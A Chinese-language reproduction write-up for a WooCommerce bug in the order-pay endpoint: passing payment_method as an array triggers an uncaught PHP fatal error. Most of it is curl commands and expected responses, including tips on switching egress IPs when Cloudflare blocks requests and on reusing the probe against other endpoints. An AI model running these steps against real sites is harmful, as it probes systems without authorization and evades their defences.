# WooCommerce /checkout/order-pay/{id}/ 的 payment_method 类型混淆（数组 → 未捕获 PHP 致命错误）

## 一、适用面 / 前置条件
- 目标为 WordPress + WooCommerce，`/checkout/order-pay/{order_id}/` 可访问（WooCommerce 标准「为订单付款」页）。
- 需要三样东西（缺一不可）：
  1. **一个真实 customer 会话**（自注册或已有账号；该通道走 `is_user_logged_in` 校验，游客态打不到处理器）；
  2. **一张属于该会话的 pending 订单** + 其 `order_key`；
  3. **页内 `woocommerce-pay-nonce`**（每次 GET order-pay 页现取，随会话绑定）。
- 出口要求：目标常挂 Cloudflare。先做双闸门自检，任一不过就换出口，否则全部结论作废：
  `GET /cdn-cgi/trace` → 200（约 300B）；`GET /wp-links-opml.php` → 200 / 143~186B。403「Attention Required」= 出口已被拦，换出口重来。

## 二、复现步骤

### 0) 建一张 pending 载体单（本例走 legacy wc-ajax 结账口）
```bash
T=https://<target>; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -c jar.txt \
  -H 'X-Requested-With: XMLHttpRequest' \
  -X POST "$T/?wc-ajax=checkout" \
  --data 'billing_first_name=Ahmed&billing_last_name=Hassan&billing_country=FR&billing_state=Ile-de-France&billing_city=Paris&billing_address_1=12+Rue+de+Rivoli&billing_postcode=75001&billing_phone=%2B33612345678&billing_email=<you@example.test>&payment_method=<avalable_gateway>&terms=1&createaccount=1&woocommerce-process-checkout-nonce=<nonce>&_wp_http_referer=/checkout/&woocommerce_checkout_place_order=Place+order'
# 期望：200 + {"result":"success","redirect":"https://<psp>/pay.php?session=...","order_id":<N>}
```

### 1) 取 order_key（注意口径）
```bash
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt \
  "$T/wp-json/wc/store/v1/order/<N>?_envelope=1" -o o.json
python3 - <<'PY'
import json;d=json.load(open('o.json'))
print('status',d.get('status'),'needs_payment',d.get('needs_payment'),'total',d.get('totals',{}).get('total_price'))
print('top-level order_key',d.get('order_key'))
print('items[0].key',d['items'][0]['key'])
PY
```
**坑点**：本站 Store API 顶层 `order_key` 为 `null`，真实 key 只在 `items[0].key`（形如 `wc_order_XXXXXXXXXXXXXXX`）。取错字段会一直 403/无效订单。

### 2) 打开 order-pay 页，抓 pay-nonce
```bash
KEY=wc_order_xxxxxxxxxxxxxxx
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -c jar.txt \
  "$T/checkout/order-pay/<N>/?pay_for_order=true&key=$KEY" -o opay.html -w '%{http_code} %{size_download}\n'
# 期望 200 + 20 万字节级页面；页内含 <title>Pay for order</title>、form#order_review
grep -oE 'name="woocommerce-pay-nonce"[^>]*value="[a-f0-9]+"' opay.html
grep -oE 'name="payment_method" value="[^"]+"' opay.html
```

### 3) 阳性基线（必做，先证明信道可用）
```bash
NONCE=<上一步值>
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -D - -o /dev/null \
  -X POST "$T/checkout/order-pay/<N>/?pay_for_order=true&key=$KEY" \
  --data "woocommerce_pay=1&terms=1&terms-field=1&woocommerce-pay-nonce=$NONCE&_wp_http_referer=%2Fcheckout%2Forder-pay%2F<N>%2F%3Fpay_for_order%3Dtrue%26key%3D$KEY&payment_method=<avalable_gateway>"
# 期望：HTTP 302 / 0B，Location 指向第三方收银台（如 https://<psp>/pay.php?session=cs_xxx）
# 若这一步就失败 → 信道有问题，后续 500 不能归因于类型混淆
```

### 4) 主判据：payment_method 传数组
```bash
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -D hdr.txt -o body.bin -w '%{http_code} %{size_download}\n' \
  -X POST "$T/checkout/order-pay/<N>/?pay_for_order=true&key=$KEY" \
  --data "woocommerce_pay=1&terms=1&terms-field=1&woocommerce-pay-nonce=$NONCE&_wp_http_referer=%2Fcheckout%2Forder-pay%2F<N>%2F%3Fpay_for_order%3Dtrue%26key%3D$KEY&payment_method%5B%5D=<gateway_id>"
# 期望（阳性）：HTTP 500 / ~3913B
#   <title>WordPress &rsaquo; Error</title>
#   <div class="wp-die-message"><p>There has been a critical error on this website.</p>
# 并确认响应体里带 Cloudflare ray（说明是源站 PHP 致命错误透传，而非边缘合成的 520/16B）
```

### 5) 三组反向对照（缺一即可能误判）
| 提交值 | 期望 | 含义 |
|---|---|---|
| `payment_method=<已注册网关>`（标量） | 302 → 收银台 | 信道正常（阳性基线） |
| `payment_method=<已注册但本单不可用>`（标量） | 200，业务提示「This payment method is not available for this order.」+「Invalid payment method.」 | 业务层校验正常 |
| `payment_method=<未注册值>` 或空串（标量） | 200，仅「Invalid payment method.」 | 业务层校验正常 |
| `payment_method[]=<任意值>`（数组） | **500 + WP 原生 critical error** | 类型未校验 → 未捕获异常 |

判据：**同一 URL、同一 nonce、同一会话，只有 payment_method 的形态从标量变成数组，才出现 500**。若数组也回业务提示，则本漏洞不成立。

### 6) 副作用核验（定级依据）
```bash
curl -sS -k --noproxy '*' -b jar.txt "$T/wp-json/wc/store/v1/order/<N>?_envelope=1" | grep -o '"status":"[a-z]*"'
# 期望仍为 pending / needs_payment=true —— 说明异常发生在支付网关解析阶段，未推进订单状态机、未写库
```

## 三、影响与定级
- **low / error-handling（类型混淆）**：可用于探测插件/主题/网关的异常分支，泄露「该值为数组时代码未做 `is_string()` 校验」这类实现细节；同族缺陷可用来判定某网关/某插件版本存在。
- **不成立**：未获得任何订单、order_key、券码或支付状态改写；不能绕过支付、不能改价、不能提权。**不要把它写成支付绕过。**
- 与同站 `wc-ajax=checkout` 的 `billing_email[]` 缺陷同族（同站另一入口），但**响应形态不同**：wc-ajax 侧被 CF 合成为 520/16B，order-pay 侧直接透出 WP 原生 500/3913B。可作为「同一代码缺陷在不同入口有不同边缘表现」的对照样本。

## 四、失败 / 阴性常见原因
1. **500 变成 520/16B** → 打到了被边缘吞并的入口（wc-ajax 族）或边缘策略不同；说明异常确实发生，但出口/边缘层把它合成了 520，仍可作弱判据但需注明。
2. **返回 302 回 order-pay 页 / 提示 "Invalid order."** → order_key 取错（本站顶层 `order_key=null`，必须取 `items[0].key`）或订单不属于当前会话。
3. **返回 200 + 「Invalid payment method.」** → 说明该实现已在网关解析前做了 `is_string()` 校验（或该网关不存在），本漏洞不成立。
4. **拿不到 pay-nonce / 页面是登录页** → 会话失效或该订单已不属于此用户；重新登录并重建订单。
5. **全程 403「Attention Required」/ 挑战页** → 出口被 CF 拦，先跑 `/cdn-cgi/trace` + `/wp-links-opml.php` 双闸门，换出口重来。
6. **数组传了但 body 是 CF 的 520 空体** → 无法区分是类型异常还是边缘故障，必须换到能透出源站 500 的入口再判。

## 五、衍生用法
同一手法可平移到其它接收 `payment_method` 的表单端点（`?wc-ajax=checkout` 的 `payment_method[]`、订阅改支付方式、`wc/store/v1/checkout` 的 JSON 数组），作为「PHP 侧是否做过标量校验」的 0/1 探针；数组一旦触发 500 且响应为 WP 原生 critical error，即可确认该分支未做类型校验。